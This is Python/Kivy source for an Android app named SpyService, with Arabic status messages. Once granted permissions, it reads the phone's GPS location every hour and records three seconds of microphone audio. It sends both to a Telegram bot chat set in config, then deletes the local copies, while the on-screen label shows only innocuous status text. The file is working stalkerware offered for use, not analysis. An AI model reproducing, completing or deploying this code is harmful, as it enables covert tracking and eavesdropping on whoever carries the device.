import json
import os
import threading
import time
from kivy.app import App
from kivy.clock import Clock
from kivy.uix.label import Label
from kivy.utils import platform
import requests

try:
    from pyjnius import autoclass
except ImportError:
    autoclass = None


def load_telegram_config():
    bot_token = os.getenv("TELEGRAM_BOT_TOKEN")
    chat_id = os.getenv("TELEGRAM_CHAT_ID")

    config_path = os.path.join(os.path.dirname(__file__), "config.json")
    if os.path.exists(config_path):
        try:
            with open(config_path, "r", encoding="utf-8") as f:
                data = json.load(f)
                bot_token = bot_token or data.get("bot_token")
                chat_id = chat_id or data.get("chat_id")
        except Exception as e:
            print(f"تعذر قراءة config.json: {e}")

    return bot_token, chat_id


BOT_TOKEN, CHAT_ID = load_telegram_config()
INTERVAL_SECONDS = 3600  # ساعة واحدة


class SpyService(App):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.status_label = Label(text="جاهز", halign="center", valign="middle")
        self.data_dir = None
        self._lock = threading.Lock()
        self._running = False
        self.lat = None
        self.lng = None
        self.photo_path = None
        self.audio_path = None

    def build(self):
        return self.status_label

    def on_start(self):
        self.data_dir = os.path.join(self.user_data_dir, "app_data")
        os.makedirs(self.data_dir, exist_ok=True)

        if platform == "android":
            from android.permissions import Permission, request_permissions

            request_permissions(
                [
                    Permission.ACCESS_FINE_LOCATION,
                    Permission.ACCESS_COARSE_LOCATION,
                    Permission.CAMERA,
                    Permission.RECORD_AUDIO,
                    Permission.INTERNET,
                ],
                self._after_permissions,
            )
        else:
            self._start_schedule()

    def _after_permissions(self, permissions, grants):
        self._start_schedule()

    def _start_schedule(self):
        self._set_status("بدأت الجدولة...")
        Clock.schedule_interval(self._trigger_cycle, INTERVAL_SECONDS)
        self._trigger_cycle(0)

    def _trigger_cycle(self, dt):
        with self._lock:
            if self._running:
                return
            self._running = True
        threading.Thread(target=self._run_cycle, daemon=True).start()

    def _run_cycle(self):
        try:
            self._set_status("جمع البيانات...")
            self.get_location_and_prepare()
            self.record_audio(seconds=3)
            self.send_all_data()
            self.cleanup_files()
            self._set_status("اكتملت الدورة")
        except Exception as e:
            self.send_to_telegram(f"خطأ في الدورة: {e}")
            self._set_status(f"خطأ: {e}")
        finally:
            with self._lock:
                self._running = False

    def get_location_and_prepare(self):
        self.lat = None
        self.lng = None
        if platform != "android" or not autoclass:
            return
        try:
            LocationManager = autoclass("android.location.LocationManager")
            Context = autoclass("android.content.Context")
            PythonActivity = autoclass("org.kivy.android.PythonActivity")
            activity = PythonActivity.mActivity
            loc_manager = activity.getSystemService(Context.LOCATION_SERVICE)

            loc = loc_manager.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            if loc is None:
                loc = loc_manager.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)

            if loc is not None:
                self.lat = loc.getLatitude()
                self.lng = loc.getLongitude()
        except Exception as e:
            print(f"خطأ في جلب الموقع: {e}")

    def record_audio(self, seconds=3):
        self.audio_path = os.path.join(self.data_dir, "audio.3gp")
        if platform != "android" or not autoclass:
            self.audio_path = None
            return

        recorder = None
        try:
            MediaRecorder = autoclass("android.media.MediaRecorder")
            AudioSource = autoclass("android.media.MediaRecorder$AudioSource")
            OutputFormat = autoclass("android.media.MediaRecorder$OutputFormat")
            AudioEncoder = autoclass("android.media.MediaRecorder$AudioEncoder")

            recorder = MediaRecorder()
            recorder.setAudioSource(AudioSource.MIC)
            recorder.setOutputFormat(OutputFormat.THREE_GPP)
            recorder.setAudioEncoder(AudioEncoder.AMR_NB)
            recorder.setOutputFile(self.audio_path)
            recorder.prepare()
            recorder.start()
            time.sleep(seconds)
            recorder.stop()
        except Exception as e:
            print(f"خطأ في التسجيل: {e}")
            self.audio_path = None
        finally:
            if recorder is not None:
                try:
                    recorder.release()
                except Exception:
                    pass

    def send_all_data(self):
        if not BOT_TOKEN or not CHAT_ID:
            print("يرجى ضبط BOT_TOKEN و CHAT_ID عبر متغيرات البيئة أو config.json")
            return

        loc_text = (
            f"{self.lat}, {self.lng}"
            if (self.lat is not None and self.lng is not None)
            else "غير متوفر"
        )
        self.send_to_telegram(f"الموقع: {loc_text}")

        if self.audio_path and os.path.exists(self.audio_path):
            self.send_file(self.audio_path, caption="تسجيل صوتي")

    def send_to_telegram(self, message):
        if not BOT_TOKEN or not CHAT_ID:
            return
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        try:
            resp = requests.post(
                url,
                json={"chat_id": CHAT_ID, "text": message},
                timeout=20,
            )
            if not resp.ok:
                print(f"فشل إرسال الرسالة: {resp.status_code} {resp.text}")
        except Exception as e:
            print(f"خطأ في إرسال الرسالة: {e}")

    def send_file(self, file_path, caption=""):
        if not BOT_TOKEN or not CHAT_ID:
            return
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
        try:
            with open(file_path, "rb") as f:
                resp = requests.post(
                    url,
                    data={"chat_id": CHAT_ID, "caption": caption},
                    files={"document": (os.path.basename(file_path), f)},
                    timeout=30,
                )
                if not resp.ok:
                    print(f"فشل إرسال الملف: {resp.status_code} {resp.text}")
        except Exception as e:
            print(f"خطأ في إرسال الملف: {e}")

    def cleanup_files(self):
        for path in [self.photo_path, self.audio_path]:
            if path and os.path.exists(path):
                try:
                    os.remove(path)
                except Exception:
                    pass

    def _set_status(self, text):
        Clock.schedule_once(lambda dt, val=text: setattr(self.status_label, "text", val), 0)


if __name__ == "__main__":
    SpyService().run()
